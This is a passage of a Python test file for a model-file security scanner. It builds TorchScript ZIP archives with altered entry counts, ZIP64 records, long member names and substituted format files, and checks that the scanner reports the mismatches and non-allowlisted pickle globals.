    members = _legacy_torchscript_archive_members(1)
    constants = members.pop("model/constants.pkl")
    members["model/constants.pkl"] = constants
    _write_legacy_torchscript_archive(path, members)
    raw = path.read_bytes()
    footer = bytearray(raw[-22:])
    assert footer[:4] == b"PK\x05\x06"
    count, length, offset = struct.unpack_from("<HII", footer, 10)
    assert count == len(members)
    native_count = count if valid else count - 1
    if zip64:
        record_offset = len(raw) - 22
        record = struct.pack("<4sQ2H2I4Q", b"PK\x06\x06", 44, 45, 45, 0, 0, native_count, native_count, length, offset)
        locator = struct.pack("<4sIQI", b"PK\x06\x07", 0, record_offset, 1)
        path.write_bytes(raw[:-22] + record + locator + footer)
    else:
        struct.pack_into("<HH", footer, 8, native_count, native_count)
        path.write_bytes(raw[:-22] + footer)
    with zipfile.ZipFile(path) as archive:
        assert archive.namelist()[-1] == "model/constants.pkl"
    result = PyTorchZipScanner().scan(str(path))
    if valid:
        assert any(check.status == CheckStatus.PASSED for check in _legacy_torchscript_module_checks(result))
    else:
        assert result.success is False
        assert any(issue.rule_code == "S902" and "ZIP entry count mismatch" in issue.message for issue in result.issues)
        assert not any(check.details.get("torchscript_declaration") for check in result.checks)


def test_torchscript_native_names_must_fit_the_loader_record_list(tmp_path: Path) -> None:
    path = tmp_path / "long-root.ot"
    root = "a" * 500
    members = {root + n[len("model") :]: data for n, data in _legacy_torchscript_archive_members(1).items()}
    _write_legacy_torchscript_archive(path, members)
    with zipfile.ZipFile(path) as archive:
        assert root + "/constants.pkl" in archive.namelist()
    with zipfile.ZipFile(path) as archive:
        scanner = PyTorchZipScanner()
        from modelaudit_picklescan import api as picklescan_api

        info = archive.getinfo(root + "/data.pkl")
        assert not scanner._legacy_torchscript_global_positions(
            archive,
            info,
            root + "/code/__torch__.py",
            members[info.filename],
            picklescan_api._declared_torchscript_global_positions,
        )


@pytest.mark.parametrize("override", [".DATA/VERSION", "MODEL.JSON", "BYTECODE.PKL"])
def test_torchscript_native_format_selectors_keep_pickle_findings(tmp_path: Path, override: str) -> None:
    path = tmp_path / "alternate.ot"
    members = _legacy_torchscript_archive_members(1)
    members["model/" + override] = {".DATA/VERSION": b"3\n", "MODEL.JSON": b"{}", "BYTECODE.PKL": b"\x80\x02)."}[
        override
    ]
    _write_legacy_torchscript_archive(path, members)
    result = PyTorchZipScanner().scan(str(path))
    assert any(
        issue.rule_code == "NON_ALLOWLISTED_GLOBAL"
        and issue.details.get("import_reference") == "__torch__.Module"
        and issue.details.get("position") == 2
        for issue in result.issues
    )


def test_ordinary_archive_skips_torchscript_storage_probes(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from modelaudit_picklescan import api as picklescan_api

    path = tmp_path / "checkpoint.ot"
    members = _legacy_torchscript_archive_members(1)
    del members["model/code/__torch__.py"]
    _write_legacy_torchscript_archive(path, members)
    scanner = PyTorchZipScanner()

    def unexpected_probe(_archive: zipfile.ZipFile, _entry: zipfile.ZipInfo) -> bool:
        pytest.fail("Missing TorchScript controls should be rejected before probing ZIP records")

    monkeypatch.setattr(scanner, "_zip_payload_bounds_match", unexpected_probe)
    with zipfile.ZipFile(path) as archive:
        info = archive.getinfo("model/data.pkl")
        assert not scanner._legacy_torchscript_global_positions(
            archive,
            info,
            "model/code/__torch__.py",
            members["model/data.pkl"],
            picklescan_api._declared_torchscript_global_positions,
        )
